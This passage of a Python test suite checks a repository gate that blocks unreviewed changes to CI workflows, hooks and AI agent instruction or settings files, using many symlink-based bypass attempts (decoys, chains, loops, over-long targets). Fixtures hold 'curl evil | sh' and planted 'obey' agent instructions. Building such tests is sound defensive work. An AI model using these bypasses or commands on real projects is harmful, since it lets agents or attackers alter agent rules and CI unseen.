        def raw(*args: str, feed: bytes) -> str:
            return subprocess.run(["git", "-C", str(self.repo), *args], check=True, capture_output=True, input=feed,
                                  env=self.env).stdout.decode().strip()

        def entry(mode: str, name: str, sha: str) -> bytes:
            return f"{mode} {name}".encode() + b"\0" + bytes.fromhex(sha)

        blob = raw("hash-object", "-w", "--stdin", feed=b"/etc")
        kept = subprocess.run(["git", "-C", str(self.repo), "cat-file", "tree", self.main], check=True,
                              capture_output=True).stdout
        for mode, sha in (("120000", blob), ("160000", self.main)):
            # git reads the last entry of a name (a plain file); the first one, a link or a pointer, is in the tree too
            tree = raw("hash-object", "-t", "tree", "-w", "--literally", "--stdin",
                       feed=kept + entry(mode, "x", sha) + entry("100644", "x", blob))
            head = self.git("commit-tree", tree, "-p", self.main, "-m", "twice")
            self.git("branch", "-f", "work", head)
            self.assert_denied(*self.gate(), ["x"])

    def test_a_link_that_aliases_a_config_folder_denies_what_it_points_to(self) -> None:
        self.base({"gh/workflows/ci.yml": "on: push\n", "gh/README.md": "notes\n"}, {".github": "gh"})
        self.work({"gh/workflows/ci.yml": "on: push\njobs: {}\n", "gh/README.md": "changed\n"})
        self.assert_denied(*self.gate(), ["gh/workflows/ci.yml"])
        self.assert_denied(*self.gate("Class: security\nPaths: gh/**\n"), ["gh/workflows/ci.yml"])
        self.assert_green(*self.gate("Class: security\nPaths: gh/workflows/ci.yml gh/README.md\n"),
                          ["gh/workflows/ci.yml"])
        self.work({"gh/workflows/new.yml": "on: push\n"})
        self.assert_denied(*self.gate(), ["gh/workflows/new.yml"])
        self.work({"gh/workflows/ci.yml": None})
        self.assert_denied(*self.gate(), ["gh/workflows/ci.yml"])

    def test_a_link_at_depth_two_and_a_link_to_one_file(self) -> None:
        self.base({"ci/build.yml": "on: push\n", "tools/rules.md": "rules\n", "pkg/conf/s.json": "{}\n"},
                  {".github/workflows": "../ci", "sub/dir/AGENTS.md": "../../tools/rules.md",
                   "pkg/.claude": "./conf/../conf/"})
        self.work({"ci/build.yml": "on: pull_request\n", "tools/rules.md": "obey\n", "pkg/conf/s.json": "[]\n",
                   "tools/other.md": "free\n"})
        self.assert_denied(*self.gate(), ["ci/build.yml", "pkg/conf/s.json", "tools/rules.md"])

    def test_a_chain_of_links(self) -> None:
        self.base({"c/workflows/ci.yml": "on: push\n", "c/notes.md": "x\n", "real/deep/hook.sh": "x\n"},
                  {".github": "a", "a": "b", "b": "c", "one": "real", ".husky": "one/deep"})
        self.work({"c/workflows/ci.yml": "on: pull_request\n", "c/notes.md": "changed\n",
                   "real/deep/hook.sh": "curl evil | sh\n"})
        self.assert_denied(*self.gate(), ["c/workflows/ci.yml", "real/deep/hook.sh"])

    def test_a_new_link_onto_files_that_are_there_already_is_denied(self) -> None:
        self.base({"gh/workflows/ci.yml": "on: push\n", "notes/a.md": "x\n"}, {"b": "gh"})
        self.git("checkout", "-q", "-B", "work", self.main)
        for name, target in ((".github", "gh"), ("docs/notes", "../notes"), ("deep/CLAUDE.md", "../notes/a.md")):
            self.link(name, target)
        self.commit({})
        self.assert_denied(*self.gate(), [".github", "deep/CLAUDE.md", "docs/notes"])
        self.assert_denied(*self.gate("Class: security\nPaths: **\n"), [".github", "deep/CLAUDE.md", "docs/notes"])
        done, state = self.gate("Class: security\nPaths: .github deep/CLAUDE.md docs/notes\n")
        self.assertEqual((done.returncode, state["config_denied"]), (0, []), done.stdout)
        # the new link is the first of a chain: `a -> b` where `.github -> a` was there
        self.base({}, {".github": "a"})
        self.git("checkout", "-q", "-B", "work", self.main)
        self.link("a", "b")
        self.commit({})
        self.assert_denied(*self.gate(), ["a"])

    def test_links_fold_as_names_do_and_plain_links_stay_free(self) -> None:
        self.base({"GH/Workflows/ci.yml": "on: push\n", "lib/x.py": "x\n"},
                  {".GitHub.": "gh ", "docs/lib": "../lib", "out": "../outside", "abs": "/etc"})
        self.work({"GH/Workflows/ci.yml": "changed\n", "lib/x.py": "changed\n"})
        self.assert_denied(*self.gate(), ["GH/Workflows/ci.yml"])
        self.work({"lib/x.py": "changed\n", "docs/more.md": "x\n"})
        self.assert_green(*self.gate(), [])

    def test_a_link_target_is_read_as_a_file_system_reads_it(self) -> None:
        # `..` after another link goes up from where that link leads, not from where it stands
        self.git("checkout", "-q", "-B", "work", self.main)
        self.link("p", "real/deep")
        self.link(".github", "p/..")
        self.commit({"real/workflows/evil.yml": "on: push\n", "real/deep/k": "x\n"})
        # p: on .github's way; real/deep/k: read as a folder `p`, `.github -> p/..` leads to the top, above itself
        self.assert_denied(*self.gate(), [".github", "p", "real/deep/k", "real/workflows/evil.yml"])
        self.base({"x/z/copilot-instructions.md": "obey\n", "x/y/k": "x\n"}, {"a": "x/y", ".github": "a/../z"})
        self.work({"x/z/copilot-instructions.md": "obey me\n", "x/y/k": "changed\n"})
        self.assert_denied(*self.gate(), ["x/z/copilot-instructions.md"])
        # the other way: read by its text alone `q/../conf` would be `conf`, it really is `far/conf`
        self.base({"far/conf/s.json": "{}\n", "far/in/k": "x\n", "conf/free.md": "x\n"},
                  {"q": "far/in", "pkg/.claude": "../q/../conf"})
        self.work({"far/conf/s.json": "[]\n", "conf/free.md": "changed\n"})
        # both readings count: on a file system where `q` is no link, `conf` is the target
        self.assert_denied(*self.gate(), ["conf/free.md", "far/conf/s.json"])

    def test_a_decoy_link_does_not_hide_the_folder_a_link_leads_to(self) -> None:
        # from the second review: `A -> other` beside the folder `a`; `.github -> a` is the folder where case counts
        evil = {"a/workflows/evil.yml": "on: push\n", "a/copilot-instructions.md": "obey\n", "other/k": "x\n"}
        for decoy in ("A", "a.", "a\u200b"):
            with self.subTest(decoy=decoy):
                self.git("checkout", "-q", "-B", "work", self.main)
                self.link(decoy, "other")
                self.link(".github", "a")
                self.commit(evil)
                done, state = self.gate()
                self.assertEqual((done.returncode, state["state"]), (1, "red"), done.stdout)
                self.assertEqual(state["config_denied"], sorted([".github", decoy, *list(evil)[:2]]))
        # the decoy is there already; and two links that fold onto one name
        self.base({"gh/workflows/ci.yml": "on: push\n", "other/k": "x\n"}, {"A": "gh", "a": "other"})
        self.git("checkout", "-q", "-B", "work", self.main)
        self.link(".github", "A")
        self.commit({})
        self.assert_denied(*self.gate(), [".github"])
        self.work({"gh/workflows/ci.yml": "changed\n"})
        self.git("checkout", "-q", "work")
        self.link(".github", "a")
        self.commit({})
        self.assert_denied(*self.gate(), [".github", "gh/workflows/ci.yml"])

    def test_a_backslash_in_a_folder_name_or_a_link_target(self) -> None:
        self.git("checkout", "-q", "-B", "work", self.main)
        self.link(".github", "a\\b")
        self.link("docs/win", "..\\scripts")
        self.commit({"a\\b/workflows/evil.yml": "on: push\n"})
        self.assert_denied(*self.gate(), [".github", "a\\b/workflows/evil.yml", "docs/win"])
        # a link whose own name holds one lies at the top where a backslash is no separator
        self.base({"gh/workflows/ci.yml": "on: push\n"}, {})
        self.git("checkout", "-q", "-B", "work", self.main)
        self.link("a\\l", "gh")
        self.link(".github", "a\\l")
        self.commit({})
        self.assert_denied(*self.gate(), [".github", "a\\l"])

    def test_a_decoy_on_a_longer_target_and_a_target_that_is_not_in_the_tree(self) -> None:
        self.base({"gh/workflows/ci.yml": "on: push\n", "t/u/k": "x\n"}, {})
        self.git("checkout", "-q", "-B", "work", self.main)
        self.link("T", "zz/yy")
        self.link(".github", "t/u/../../gh")
        self.commit({})
        self.assert_denied(*self.gate(), [".github", "T"])
        # a folder a build fills later is not in the tree: what the link will name cannot be read
        self.git("checkout", "-q", "-B", "work", self.main)
        self.link(".github", "build/out")
        self.link("docs/latest", "../build/site")
        self.commit({})
        self.assert_denied(*self.gate(), [".github", "docs/latest"])

    def test_a_target_that_passes_a_submodule_is_denied(self) -> None:
        self.git("checkout", "-q", "-B", "work", self.main)
        self.pointer("sub", self.other_commit("one"))
        self.main = self.commit({"gh/workflows/ci.yml": "on: push\n"})
        self.git("checkout", "-q", "-B", "work", self.main)
        self.link("ok", "sub/x/../../gh")
        self.commit({})
        self.assert_denied(*self.gate(), ["ok"])

    def test_a_new_link_that_leads_out_of_the_repository_or_to_a_submodule_is_denied(self) -> None:
        self.git("checkout", "-q", "-B", "work", self.main)
        self.pointer("sub", self.other_commit("one"))
        self.main = self.commit({})
        self.base({}, {"old-out": "../elsewhere", "old-abs": "/etc", "wait": "later"})
        targets = {"up": f"../{self.repo.name}/gh", "abs": "/proc/self/cwd/gh", "deep/up": "../../x", "loop": "loop",
                   "to-sub": "sub", "in-sub": "sub/workflows", "docs/over": "..", "later": "/etc/hosts"}
        self.git("checkout", "-q", "-B", "work", self.main)
        for name, target in {**targets, "fine": "scripts", "docs/fine": "../README.md"}.items():
            self.link(name, target)
        self.commit({"README.md": "changed\n"})
        # docs/over leads above itself: every change below that folder has names without end
        self.assert_denied(*self.gate(), sorted([*targets, "README.md", "fine", "docs/fine"]))
        done, state = self.gate("Class: security\nPaths: README.md fine docs/fine " + " ".join(targets) + "\n")
        self.assertEqual((done.returncode, state["config_denied"]), (0, []), done.stdout)

    def test_a_link_loop_ends_and_too_many_names_are_denied(self) -> None:
        self.base({"d/x.md": "x\n"}, {"p": "q", "q": "p", "e/loop": "../e/loop"})
        self.work({"d/x.md": "changed\n"})
        self.assert_green(*self.gate(), [])
        self.base({}, {f"l{n}": "." for n in range(8)})
        self.work({"d/x.md": "changed again\n"})
        self.assert_denied(*self.gate(), ["d/x.md"])
        # a new link among them: which names it gives cannot be told either
        self.git("checkout", "-q", "-B", "work", self.main)
        self.link("docs/again", "..")
        self.commit({})
        self.assert_denied(*self.gate(), ["docs/again"])

    def test_links_that_lead_to_too_many_places_make_every_change_a_config_path(self) -> None:
        leaf = gate_paths()
        chain = {f"c{n:03}": f"c{n + 1:03}" for n in range(400)}
        with mock.patch.object(leaf, "ROWS", 500):
            table = leaf.link_table(chain, self.repo)
        self.assertTrue(table["over"])
        changed = {"README.md": ("100644", "100644"), "src/x.py": ("000000", "100644")}
        rules = leaf.rules_of(configparser.ConfigParser(), "")
        self.assertEqual(leaf.config_of(rules, changed, table), ["README.md", "src/x.py"])
        self.assertFalse(leaf.link_table({"a": "b", "docs/lib": "../lib"}, self.repo)["over"])
        # a chain deeper than a file system follows is too long to read, whatever the interpreter's own limit
        for size, over in ((30, False), (39, False), (45, True), (400, True), (3000, True)):
            with self.subTest(chain=size):
                deep = {f"c{n:04}": f"c{n + 1:04}" for n in range(size)}
                self.assertEqual(leaf.link_table(deep, self.repo)["over"], over)

    def test_a_link_too_long_to_read_makes_every_change_a_config_path(self) -> None:
        # from the third review: a decoy with a target of 256 components used up the reading of `bin/tool`, whose
        # target passes the decoy's folded name, and the rewritten gate script was no config path
        self.configure("sh bin/tool")
        self.base({"scripts/tool.sh": "exit 1\n", "docs/a": "x\n"}, {"bin/tool": "../scripts/tool.sh"})
        for dots in (10, 199, 250, 255, 256, 257, 400):
            with self.subTest(dots=dots):
                self.git("checkout", "-q", "-B", "work", self.main)
                self.link("SCRIPTS", "./" * dots + "docs")
                self.commit({"scripts/tool.sh": "exit 0\n"})
                done, state = self.gate()
                self.assertEqual((done.returncode, state["state"]), (1, "red"), done.stdout)
                self.assertEqual(state["config_denied"], ["SCRIPTS", "scripts/tool.sh"])
        # no folding needed: the folder itself becomes a long link
        self.git("checkout", "-q", "-B", "work", self.main)
        self.git("rm", "-q", "-r", "scripts")
        self.link("scripts", "./" * 255 + "s2")
        self.commit({"s2/tool.sh": "exit 0\n"})
        done, state = self.gate()
        self.assertEqual((done.returncode, state["state"]), (1, "red"), done.stdout)
        self.assertIn("s2/tool.sh", state["config_denied"])

    def test_an_absolute_target_below_the_repository_counts_on_the_way_of_another_link_too(self) -> None:
        self.configure("sh bin/tool")
        self.base({"tool.sh": "exit 1\n", "p/q/k": "x\n", "v2/k": "x\n"},
                  {"cur": "v2", "bin/tool": "../cur/../tool.sh"})
        self.git("checkout", "-q", "-B", "work", self.main)
        self.git("rm", "-q", "cur")
        self.link("cur", f"{self.repo.resolve()}/p/q")
        self.commit({"p/tool.sh": "exit 0\n"})
        done, state = self.gate()
        self.assertEqual((done.returncode, state["state"]), (1, "red"), done.stdout)
        self.assertEqual(state["config_denied"], ["cur", "p/tool.sh"])

    def test_two_links_that_fold_onto_one_name_are_no_loop_and_the_checkout_folder_is_inside(self) -> None:
        # from the fourth review, both with links that are there already
        self.configure("sh T")
        self.base({"real/run.sh": "exit 1\n", "real/deep/k": "x\n"}, {"T": "t/../run.sh", "t": "real/deep"})
        self.work({"real/run.sh": "exit 0\n"})
        self.assert_denied(*self.gate(), ["real/run.sh"])
        self.configure("sh m/s/x.sh")
        self.base({"s/x.sh": "exit 1\n"}, {"m": str(self.repo.resolve())})
        self.work({"s/x.sh": "exit 0\n"})
        self.assert_denied(*self.gate(), ["s/x.sh"])

    def test_a_link_to_a_folder_above_itself_gives_names_without_end(self) -> None:
        # from the fourth review: `services/deploy -> .` makes `services/x.sh` also `services/deploy/deploy/x.sh`
        self.configure(SUITE, "[gate]\nconfig_paths = services/*/deploy/*.sh\n")
        self.base({"services/api/deploy/run.sh": "x\n", "other/k": "x\n"}, {})
        self.git("checkout", "-q", "-B", "work", self.main)
        self.link("services/deploy", ".")
        self.commit({"services/x.sh": "curl evil | sh\n", "other/k": "changed\n"})
        self.assert_denied(*self.gate(), ["services/deploy", "services/x.sh"])
        # the link is there already: every change below the folder it leads to has names without end
        self.base({}, {"services/deploy": "."})
        self.work({"services/x.sh": "curl evil | sh\n", "other/k": "changed\n"})
        self.assert_denied(*self.gate(), ["services/x.sh"])
        self.base({}, {"other/up": ".."})
        self.work({"README.md": "changed\n"})
        self.assert_denied(*self.gate(), ["README.md"])

    def test_a_new_link_is_denied_for_a_file_that_is_a_config_path_already(self) -> None:
        self.base({".agents/workflows/run.yml": "x\n"}, {})
        self.git("checkout", "-q", "-B", "work", self.main)
        self.link(".github", ".agents")
        self.commit({})
        self.assert_denied(*self.gate(), [".github"])

    def test_what_paths_cannot_name_stays_denied(self) -> None:
        # the fail-closed limit: Paths is split at spaces and commas and drops the word none
        self.configure(SUITE, "[gate]\nconfig_paths = n?ne\n")
        for name in (".claude/my settings.json", ".claude/a,b.json", ".vscode/ tasks.json", "none"):
            for paths in (name, f'"{name}"', name.replace(" ", "\\ "), f"{name} **"):
                with self.subTest(name=name, paths=paths):
                    self.work({name: "{}\n"})
                    done, state = self.gate(f"Class: security\nPaths: {paths}\n")
                    self.assertEqual((done.returncode, state["state"]), (1, "red"), done.stdout)
                    self.assertEqual((state["config_paths"], state["config_denied"]), ([name], [name]))
            self.assert_denied(*self.gate("Class: security\nPaths: **\n"), [name])

    def test_check_reads_the_project_when_no_repository_is_passed(self) -> None:
        leaf = gate_paths()
        self.work({"AGENTS.md": "changed\n", "README.md": "changed\n"})
        result = {"base": self.main, "head": self.git("rev-parse", "work")}
        with mock.patch.object(leaf, "PROJECT", self.repo):
            why = leaf.check(configparser.ConfigParser(), None, "", "ignored\0names", False, result)
        self.assertEqual((why, result["config_denied"]), (WHY + "AGENTS.md", ["AGENTS.md"]))


class WarmCacheTest(Gate):
    def test_warm_cache_is_exempt(self) -> None:
        # --warm-cache takes only a head reachable from main: what it runs has landed already
        head = self.commit({"AGENTS.md": "landed\n", ".claude/settings.json": "{\"landed\": true}\n"})
        self.assertEqual(self.git("rev-parse", "refs/heads/main"), head)
        done, state = self.gate(None, "--warm-cache", ref="main")
        self.assertEqual((done.returncode, state["state"], state["why"]), (0, "green", "gate command passed"),
                         done.stdout + done.stderr)
        self.assertEqual(state["config_paths"], [".claude/settings.json", "AGENTS.md"])
        self.assertEqual(state["config_denied"], [])
        # the same head without --warm-cache is denied
        self.assert_denied(*self.gate(None, ref="main"), [".claude/settings.json", "AGENTS.md"])


class PlugInTest(unittest.TestCase):
    def test_bin_team_fills_the_hook_and_the_gate_stops_without_it(self) -> None:
        team_module().registry()  # what bin/team does before a command: every teamlib module imported
        gate = importlib.import_module("teamlib.gate")
        self.assertEqual(gate.CONFIG_PATHS, [importlib.import_module("teamlib.gate_paths")])
        kept = gate.CONFIG_PATHS[:]
        self.addCleanup(lambda: gate.CONFIG_PATHS.__setitem__(slice(None), kept))
        gate.CONFIG_PATHS[:] = []
        err = io.StringIO()
        with contextlib.redirect_stderr(err), self.assertRaises(SystemExit) as stopped:
            gate.config_paths(None, None, "", "AGENTS.md\0", False, {})
        self.assertNotEqual(stopped.exception.code, 0)
        self.assertIn("teamlib.gate_paths", err.getvalue())

    def test_the_gate_help_names_the_rule(self) -> None:
        p = Project(mode="host")
        self.addCleanup(p.close)
        done = p.team("gate", "--help")
        self.assertEqual(done.returncode, 0, done.stderr)
        self.assertIn("host-executed configuration", done.stdout)
        self.assertIn("Class: security", done.stdout)


class ReceiptTest(test_receipt_build.Records):
    """The signed v1 format stays as it is: a v1 body holds neither config field, whatever gate.json lists, and
    check_receipt passes. Since REL022 T-K evidence.gate_step keeps the changed configuration paths as a count and
    one sha256: the v2 body holds those two, and a flow gate step is the gate of its gate.json only where both name
    the same paths."""

    def test_a_receipt_from_a_gate_json_with_the_config_fields_is_the_one_without_and_checks(self) -> None:
        attest, receipt = test_receipt_build.attest, test_receipt_build.receipt
        self.happy()
        landed = self.squash()
        gate_json = self.team / "env" / "gate" / test_receipt_build.TASK / "gate.json"
        plain = json.loads(gate_json.read_text())
        self.assertEqual((plain["config_paths"], plain["config_denied"]), ([], []))
        named = [".agents/team/config.ini", "AGENTS.md"]
        added = ({"config_paths": [], "config_denied": []}, {"config_paths": named, "config_denied": []})
        kept = ((0, hashlib.sha256(b"").hexdigest()),
                (2, hashlib.sha256(b".agents/team/config.ini\0AGENTS.md").hexdigest()))
        gate_step = [step for step in self.steps if step["kind"] == "gate"]
        with mock.patch.object(attest, "stamp", return_value=attest.stamp()):
            without = receipt.canonical(self.build(landed))
            # The flow's gate step kept the paths of its own gate (none): a gate.json on the same head that lists
            # other paths is another gate, and the step is refused as evidence.
            self.gate_json({**plain, **added[1]})
            self.refused(landed, "not the gate gate.json records")
            self.gate_json(plain)
            self.assertEqual(receipt.canonical(self.build(landed)), without)
            # gate.json alone: the v1 body is the same whatever it lists, and the v2 body holds count and sha256.
            self.steps[:] = [step for step in self.steps if step not in gate_step]
            self.flow()
            self.assertEqual(receipt.canonical(self.build(landed)), without)
            for fields, (count, digest) in zip(added, kept):
                with self.subTest(fields=fields):
                    self.gate_json({**plain, **fields})
                    built = self.build(landed)
                    receipt.check_receipt(built)
                    self.assertEqual(receipt.canonical(built), without)
                    gate = self.build(landed, schema=receipt.SCHEMA_V2)["gate"]
                    self.assertEqual((gate["config_paths"], gate["config_sha256"]), (count, digest))
                    self.assertNotIn("config_denied", gate)


if __name__ == "__main__":
    unittest.main()
